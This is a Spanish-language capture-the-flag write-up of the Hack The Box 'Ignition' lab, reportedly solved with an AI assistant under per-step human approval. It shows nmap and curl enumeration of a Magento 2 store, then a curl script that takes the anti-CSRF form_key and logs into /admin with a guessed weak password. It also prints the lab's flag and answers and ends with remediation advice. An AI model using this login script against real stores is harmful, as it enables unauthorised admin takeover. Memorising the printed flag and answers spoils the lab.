# HTB — Ignition Writeup

![difficulty](https://img.shields.io/badge/difficulty-Very%20Easy-brightgreen)
![os](https://img.shields.io/badge/OS-Linux-blue)
![category](https://img.shields.io/badge/category-Web-orange)

> Máquina **Ignition** de Hack The Box (Very Easy, Linux). Laboratorio autorizado.
> Compromiso vía panel de administración de **Magento 2** con credencial débil.
>
> 🤖 **Pentest asistido por IA:** resuelto con **Claude Code** (Opus 4.8) usando la
> skill `performing-web-application-penetration-test`, que aplica la metodología
> **OWASP WSTG**. La IA propuso cada comando, yo aprobé cada acción fase por fase
> (recon → enum → auth → explotación), y la IA guardó y correlacionó las salidas.

---

## TL;DR

1. Único puerto abierto: **80/tcp** (nginx).
2. La web es una tienda **Magento 2**; requiere el vhost `ignition.htb` en `/etc/hosts`.
3. Panel de admin expuesto en `/admin`.
4. Credencial débil **`admin:qwerty123`** (cumple la política de Magento y está en el top de contraseñas comunes).
5. La flag se muestra en el dashboard tras el login.

**Flag:** `797d6c988d9dc5865e010b9410f247e0`

---

## 1. Reconocimiento

### Descubrimiento de puertos

```bash
nmap -p- --min-rate 2000 -T4 ignition.htb -oA scans/01_allports
```

```
PORT   STATE SERVICE
80/tcp open  http
```

Solo un puerto abierto. Máquina puramente web.

### Detección de versión

```bash
nmap -p80 -sC -sV ignition.htb -oA scans/02_port80
```

```
80/tcp open  http    nginx 1.14.2
|_http-title: Home page
|_http-server-header: nginx/1.14.2
```

### Configuración del vhost

Al visitar `http://10.129.1.27/`, la web genera todos los enlaces hacia
`http://ignition.htb/...`. Añadimos el virtual host a `/etc/hosts`:

```bash
echo "10.129.1.27  ignition.htb" | sudo tee -a /etc/hosts
```

---

## 2. Enumeración web

### Fingerprint

```bash
curl -sI http://ignition.htb/
curl -s http://ignition.htb/ | grep -i magento
```

El HTML revela rutas de assets `static/version.../frontend/Magento/luma/...` y una
`Content-Security-Policy` con integraciones de pago (Authorize.net, PayPal,
Cardinal Commerce). **Es Magento 2** (tema Luma).

### Rutas relevantes

```bash
for p in admin customer/account/login checkout/cart rest/all/schema; do
  echo -n "/$p -> "; curl -s -o /dev/null -w "%{http_code}\n" http://ignition.htb/$p
done
```

```
/admin                   -> 200   <-- panel de administración
/customer/account/login  -> 200
/checkout/cart           -> 200
/rest/all/schema         -> 200
```

El **panel de administración de Magento** está expuesto en `/admin`.

---

## 3. Explotación — login de admin

Magento **no aplica bloqueo de cuenta ni rate-limiting** por defecto en el login,
así que es susceptible a fuerza bruta. Su política de contraseñas exige un mínimo
de 7 caracteres con al menos 2 clases de caracteres (letras + números).

Cruzando esa política con las **contraseñas más comunes de 2023**, el candidato
evidente es **`qwerty123`** (las más típicas como `123456` o `password` no cumplen
la política).

El login envía un `form_key` anti-CSRF, así que hay que obtenerlo antes de cada POST:

```bash
J=$(mktemp)
FK=$(curl -s -c "$J" http://ignition.htb/admin/ | grep -oP "var FORM_KEY = '\K[^']+")
curl -s -b "$J" -c "$J" -o /dev/null \
  --data-urlencode "form_key=$FK" \
  --data-urlencode "login[username]=admin" \
  --data-urlencode "login[password]=qwerty123" \
  http://ignition.htb/admin/index/index/
curl -s -b "$J" -L http://ignition.htb/admin/admin/dashboard/ > dashboard.html
```

Login válido → dashboard autenticado.

---

## 4. Flag

La flag se muestra directamente en el dashboard de administración:

```bash
grep -i 'flag' dashboard.html
```

```
Congratulations, your flag is: 797d6c988d9dc5865e010b9410f247e0
```

**Flag:** `797d6c988d9dc5865e010b9410f247e0`

---

## Preguntas del módulo (HTB)

| Pregunta | Respuesta |
|---|---|
| Código HTTP al visitar `http://IP/` | `200` |
| Virtual host esperado | `ignition.htb` |
| Fichero de pares dominio→IP en Linux | `/etc/hosts` |
| URL del login de Magento | `http://ignition.htb/admin` |
| Contraseña del admin | `qwerty123` |
| Flag | `797d6c988d9dc5865e010b9410f247e0` |

---

## Lecciones / remediación

- **Nunca** usar contraseñas del top de listas comunes, aunque cumplan la política mínima.
- Activar **bloqueo de cuenta**, **Captcha** y **2FA** en el admin de Magento (2.4 lo trae de serie).
- Cambiar la ruta por defecto `/admin` y restringir el backend por IP/VPN.
- Mantener Magento actualizado.

---

## Herramientas usadas

`nmap` · `curl` · `gobuster/ffuf` (enum de directorios) · metodología OWASP WSTG

## IA en el flujo de trabajo (AI-assisted pentesting)

Este writeup se resolvió con un flujo **human-in-the-loop**:

- **Claude Code (Opus 4.8)** como asistente, cargando la skill
  `performing-web-application-penetration-test` (framework OWASP WSTG).
- La IA **propuso** cada comando explicando su propósito; **el operador aprobó**
  cada acción antes de tocar el objetivo (fase por fase), manteniendo el control.
- La IA **ejecutó, guardó y correlacionó** las salidas en una estructura de
  carpetas (`scans/`, `web/`, `loot/`, `exploits/`, `notes/`) y **redactó** el
  reporte formal (findings con CVSS) y esta documentación.

> El criterio, la autorización y la validación siguen siendo humanos. La IA
> acelera enumeración, correlación y documentación — no sustituye el juicio del
> analista ni el consentimiento de scope.
